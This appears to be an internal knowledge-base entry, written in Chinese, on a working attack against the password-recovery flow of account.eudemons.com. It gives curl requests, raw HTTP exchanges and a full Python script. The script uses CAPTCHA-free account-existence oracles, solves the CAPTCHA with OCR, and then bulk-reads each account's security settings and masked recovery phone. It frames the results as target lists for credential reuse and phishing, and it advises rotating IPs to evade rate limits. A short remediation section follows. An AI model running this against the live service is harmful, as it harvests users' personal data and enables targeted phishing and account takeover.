# eudemons 账号中心找回密码链：匿名账号存在性 + 密保手机/身份项绑定枚举

## 一句话结论

`https://account.eudemons.com/v3/Handler/Default.ashx` 的忘记密码链路里，**账号查询发生在图形验证码校验之前**，
所以不用过验证码就能判账号是否存在（两条独立 oracle）；再过一次图（会话绑定 PNG，ddddocr 可解）后，
同一 Session 即可对**任意 username** 读取身份认证配置与掩码密保手机，批量产出「账号 → 密保手机绑定」判定表。

| 判定目标 | Action / Business | 存在账号 | 不存在账号 |
|---|---|---|---|
| 账号存在性（免验证码 #1） | `directlyselectcheckwayV2` / `passwordsafe` | 约 361B，`{"Code":20401,"Message":"The Validation Code entered is incorrect, please enter again."}` | 约 319B，`{"Code":20401,"Message":"Invalid Account ID!"}` |
| 账号存在性（免验证码 #2） | `IdentityAuthenticationOption` / `IdentityAuthentication`，`operation=9` | 约 247B，`"Identity Authentication Failed."` | 约 235B，`"Invalid Account ID!"` |
| 已验证解除的同一链路 | `directlyselectcheckwayV2`，`validater=<正确图形码>` | 约 300B，`{"Code":20602}`（验证码通过、进入业务层） | `"Invalid Account ID!"` |
| 身份项/密保绑定 | 同上会话 + `IdentityAuthenticationOption&operation=9&username=<目标>` | 约 222B，JSON 含 `IdentityItems/PwdMobile/...` | `"Invalid Account ID!"` |

> 判据以 **Message 文案** 为准，字节数只是辅助（随 `Rnd`/字段顺序会有几个字节浮动）。

## 前置条件

1. 目标 `https://account.eudemons.com` 可达（openresty + ASP.NET）。
2. 匿名：**无需 Cookie、无需登录、无需 Referer**。实测建议带
   `Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm`，与前端一致、少踩分支。
3. 请求体**必须**带 `EncryptionVersion=1742801402`（本环境实测值；该链是非 type-1 参数，明文提交即可）。
4. `Rnd` 任意小数即可（前端防缓存用）。
5. 第 3、4 步需要 `pip install requests ddddocr`（离线 OCR，PNG 清晰 4 位，命中率高）。

## 第 1 步：免验证码的账号存在性 oracle（主）

```bash
curl -s -o body.txt -w '%{http_code} %{size_download}\n' \
  -X POST https://account.eudemons.com/v3/Handler/Default.ashx \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm' \
  --data 'Action=directlyselectcheckwayV2&Business=passwordsafe&username=admin&validater=zzzz&Rnd=0.6611&EncryptionVersion=1742801402'
cat body.txt
```

原始请求/响应：

```http
POST /v3/Handler/Default.ashx HTTP/1.1
Host: account.eudemons.com
Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm
Content-Type: application/x-www-form-urlencoded

Action=directlyselectcheckwayV2&Business=passwordsafe&username=admin&validater=zzzz&Rnd=0.6611&EncryptionVersion=1742801402
```

```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 361

{"Url":null,...,"Code":20401,"Message":"The Validation Code entered is incorrect, please enter again.","IsPwdMobileEnable":false,...}
```

把 `username=admin` 换成随机串 `zzqx9x9x9`：

```http
HTTP/1.1 200 OK
Content-Length: 319

{"Url":null,...,"Code":20401,"Message":"Invalid Account ID!","IsPwdMobileEnable":false,...}
```

关键点：两次 `validater` 都是错的 `zzzz`，但**已存在账号先被查到了**（返回验证码错误），
不存在账号在账号校验阶段就被拦下（返回 `Invalid Account ID!`）。所以这是免验证码的存在性 oracle。

## 第 2 步：第二条免验证码 oracle（交叉确认）

```bash
curl -s -o b2.txt -w '%{http_code} %{size_download}\n' \
  -X POST https://account.eudemons.com/v3/Handler/Default.ashx \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm' \
  --data 'Action=IdentityAuthenticationOption&Business=IdentityAuthentication&operation=9&username=admin&Rnd=0.4511&EncryptionVersion=1742801402'
cat b2.txt
```

- 存在：`200 / ~247B`，`"Identity Authentication Failed."`
- 不存在：`200 / ~235B`，`"Invalid Account ID!"`

两条 oracle 同时分叉（主 oracle 361/319 + 副 oracle 247/235）才算结论成立，避免落在限流/降级分支。

## 第 3 步：解一次图形验证码，拿到可用会话

```bash
# 1) 同一个 cookie jar 取图
curl -s -c jar.txt -o vcode.png \
  'https://account.eudemons.com/vcode.gif.ashx?pid=VerifyCode_Business_GetPassword&TextCount=4&t=0.3131'
# 响应头会下发 Set-Cookie: ASP.NET_SessionId=<...>; path=/; HttpOnly; SameSite=Lax
# 2) 离线 OCR（ddddocr）
python3 -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('vcode.png','rb').read()))"
# 3) 回填 validater，直到 Code=20602
curl -s -b jar.txt -X POST https://account.eudemons.com/v3/Handler/Default.ashx \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm' \
  --data 'Action=directlyselectcheckwayV2&Business=passwordsafe&username=admin&validater=<OCR结果>&Rnd=0.9131&EncryptionVersion=1742801402'
# → {"Code":20602,...}  验证码通过
```

要点：**图形码是会话绑定的**（`ASP.NET_SessionId`），必须用同一个 jar/`requests.Session`。
验证码是 4 位 PNG（约 10KB），ddddocr 可直接识别，不重试也可一次过。

## 第 4 步：同一会话跨账号读身份项 / 密保手机

```bash
# 换成任意 username，会话无需重新解图
curl -s -b jar.txt -X POST https://account.eudemons.com/v3/Handler/Default.ashx \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm' \
  --data 'Action=IdentityAuthenticationOption&Business=IdentityAuthentication&operation=9&username=admin&Rnd=0.7711&EncryptionVersion=1742801402'
```

实测回显（admin，未绑手机）：

```json
{"CooperatorID":100,"IdentityItems":4,"IdentityItemsNotFilled":0,"BusinessType":0,
 "SecurityCodeTitle":"Security Code","IsIdCard":true,"PwdMobile":"",
 "IsNeedEmailCode":true,"IsPwdEmailEnable":true,"Code":20602}
```

字段语义（按实测位图反推，已用“只有密保问题”的账号校验过 4 位）：

| 字段 | 含义 |
|---|---|
| `IdentityItems` | 位图。`4`=密保问题，`8`=密保邮箱，`32`=密保手机；可位或 |
| `PwdMobile` | **掩码密保手机**（未绑定为空串） |
| `IsIdCard` | 是否已绑身份证 |
| `IsPwdEmailEnable` / `IsNeedEmailCode` | 找回链路是否启用邮箱/邮箱验证码 |
| `SecurityCodeTitle` | 该账号的密保提示文案 |

同一会话换 `username=zzqx9x9x9` → `235B / "Invalid Account ID!"`，证明可以按会话连续扫任意账号。

## 批量脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""eudemons account 找回密码链枚举
用法:
  python enum.py probe  <username>            # 免验证码存在性（主 oracle，无需 Cookie）
  python enum.py probe2 <username>            # 免验证码存在性（副 oracle）
  python enum.py dump   <u1> [<u2> ...]       # 过图后跨账号取身份项/密保手机
依赖: pip install requests ddddocr
"""
import sys, random, json, time, requests

BASE = "https://account.eudemons.com/v3/Handler/Default.ashx"
VIMG = "https://account.eudemons.com/vcode.gif.ashx?pid=VerifyCode_Business_GetPassword&TextCount=4&t={t}"
EV   = "1742801402"
HDR  = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36",
    "Content-Type": "application/x-www-form-urlencoded",
    "Referer": "https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm",
}

def _post(s, data):
    data = dict(data, Rnd=random.random(), EncryptionVersion=EV)
    r = s.post(BASE, data=data, headers=HDR, timeout=20)
    return r.status_code, len(r.content), r.text

def judge(code, n, body):
    if "Invalid Account ID" in body:
        return "NOT_EXIST"
    if "The Validation Code entered is incorrect" in body or "Identity Authentication Failed" in body:
        return "EXIST"
    if '"Code":20602' in body or "IdentityItems" in body:
        return "EXIST+OPEN"
    return "UNKNOWN"

def probe(u, second=False):
    s = requests.Session()
    if second:
        data = {"Action": "IdentityAuthenticationOption", "Business": "IdentityAuthentication",
                "operation": "9", "username": u}
    else:
        data = {"Action": "directlyselectcheckwayV2", "Business": "passwordsafe",
                "username": u, "validater": "zzzz"}
    code, n, body = _post(s, data)
    print(f"[probe{'2' if second else ''}] {u}\t{code}\t{n}B\t{judge(code,n,body)}")
    return body

def solve_captcha(s):
    import ddddocr
    img = s.get(VIMG.format(t=random.random()), headers={"Referer": HDR["Referer"]}, timeout=20).content
    return ddddocr.DdddOcr(show_ad=False).classification(img)

def dump(users):
    s = requests.Session()
    for attempt in range(1, 6):
        cap = solve_captcha(s)
        code, n, body = _post(s, {"Action": "directlyselectcheckwayV2", "Business": "passwordsafe",
                                  "username": users[0], "validater": cap})
        print(f"[captcha#{attempt}] {cap} -> {code}/{n}B")
        if '"Code":20602' in body:
            break
        time.sleep(1)
    else:
        print("[!] 图形码连续失败，检查 OCR/会话是否复用"); return

    for u in users:
        code, n, body = _post(s, {"Action": "IdentityAuthenticationOption",
                                  "Business": "IdentityAuthentication",
                                  "operation": "9", "username": u})
        verdict = judge(code, n, body)
        try:
            j = json.loads(body)
        except Exception:
            print(f"{u}\t{code}\t{n}B\t{verdict}\t{body[:120]}"); time.sleep(0.5); continue
        print(f"{u}\t{code}\t{n}B\t{verdict}\tIdentityItems={j.get('IdentityItems')} "
              f"PwdMobile={j.get('PwdMobile')!r} IsIdCard={j.get('IsIdCard')} "
              f"IsPwdEmailEnable={j.get('IsPwdEmailEnable')} IsNeedEmailCode={j.get('IsNeedEmailCode')}")
        time.sleep(0.5)

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print(__doc__); sys.exit(1)
    cmd, rest = sys.argv[1], sys.argv[2:]
    if cmd == "probe":
        probe(rest[0])
    elif cmd == "probe2":
        probe(rest[0], second=True)
    elif cmd == "dump":
        dump(rest)
```

输出解读：
- `EXIST` / `NOT_EXIST` 来自文案判据；
- `IdentityItems` 含 `32` 且 `PwdMobile` 非空 = 该账号绑了密保手机（可用于筛选高价值目标）；
- 连续多个 `UNKNOWN` 先做 `admin` / 随机串正负对照，再考虑限流。

## 已尝试但未成立的边界（别浪费时间）

- **`MobileCheckCodeSend`**（`Business=PasswordMobile&operation=9`）：匿名可达，但 `validater` 错时只回
  172B `{"TimesAvailable":0,"MobileFormat":null,"SentSuccessfully":true,"ValidaterShowInt":0,"Code":20401,"Message":"The Validation Code entered is incorrect..."}`。
  `SentSuccessfully=true` 是误导字段，**本次未验证真实短信下发**，也未对真实手机号触发，不要据此宣称可短信轰炸。
- **别用这套结果去撞登录**：account 登录已切 `/web/loginv6` + `/handshake` + WASM(safeLogin) + 滑块，
  参数走 10299 RSA 加密；本条只产出枚举面，不等于账号接管。
- 只带 `username` 不带 `Business` / 不带 `EncryptionVersion` 属未验证分支，不要拿失败结论去否定 oracle。

## 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 两条 oracle 都回同一文案、长度一致 | `username` 参数名被改错或落到了别的 Action 分支；对照前端 `/v3/GetPasswordDirectlyV2.htm` 的提交字段 |
| 366/324B 之类轻微浮动 | 正常，`Rnd`/时间戳字段影响；**以 Message 文案判** |
| 解图一直回 20401 | 没用同一 `ASP.NET_SessionId`（图形码是会话绑定），或 OCR 读错；重取图并复用 Session |
| 大量请求后全部降级/超时 | 服务端限频；降速（≥0.5s/请求）、换出口 IP，并定期用随机串做负对照 |
| `Code` 变成 10299 | 打到了登录/AJAX 加固链路（需要 RSA 参数加密），不是找回密码链 |

## 影响与定位

1. 匿名批量判定账号是否存在 → 有效账号字典（供后续凭据复用/社工）；
2. 一次解图后批量读出**任意账号的密保方式与掩码手机号** → 定向「找回密码」钓鱼时可按“已绑手机/仅密保问题”筛选受害者，
   并据此选择话术（例如对只绑密保问题的账号走人工申诉/客服话术）；
3. 掩码手机 + 身份项位图属 PII 关联信息，多处组合可辅助账号归属判断。

> 本次未取得任何会话、未改密、未发短信；仅匿名只读查询。

## 修复建议

1. 所有“账号是否存在”的判定分支统一返回同文案、同长度（含图形码错误时），且**先校验图形码再做账号查询**；
2. `IdentityAuthenticationOption` 要求有效业务会话，并与首次查询的 username 绑定 / 加二次验证，禁止一次解图后跨账号复用；
3. 按 IP + Session 双维度限频，并记录异常枚举行为；
4. `PwdMobile` 掩码位数与格式对未通过身份校验的请求不返回。

## 与既有条目的关系

- 本条（`account.eudemons.com` 找回密码链）与 `support.eudemons.com` 的
  `usernamecheck` 1 字节 oracle（kb 条目 545）是**不同主机、不同 Action 的两套面**：
  前者免验证码判账号存在性 + 解图后读密保绑定，后者 1 字节直接判账号/手机号存在性。打 eudemons 时两条可并用。
- support 侧的验证码 OCR 复用见 kb 条目 539（同一 ddddocr 手法，不同 pid）。

## 来源

finding#484 / task#13；2026-11-10 实测（curl + python3.13 ddddocr，经平台代理抓包），流量与回显见 `verified_note`。
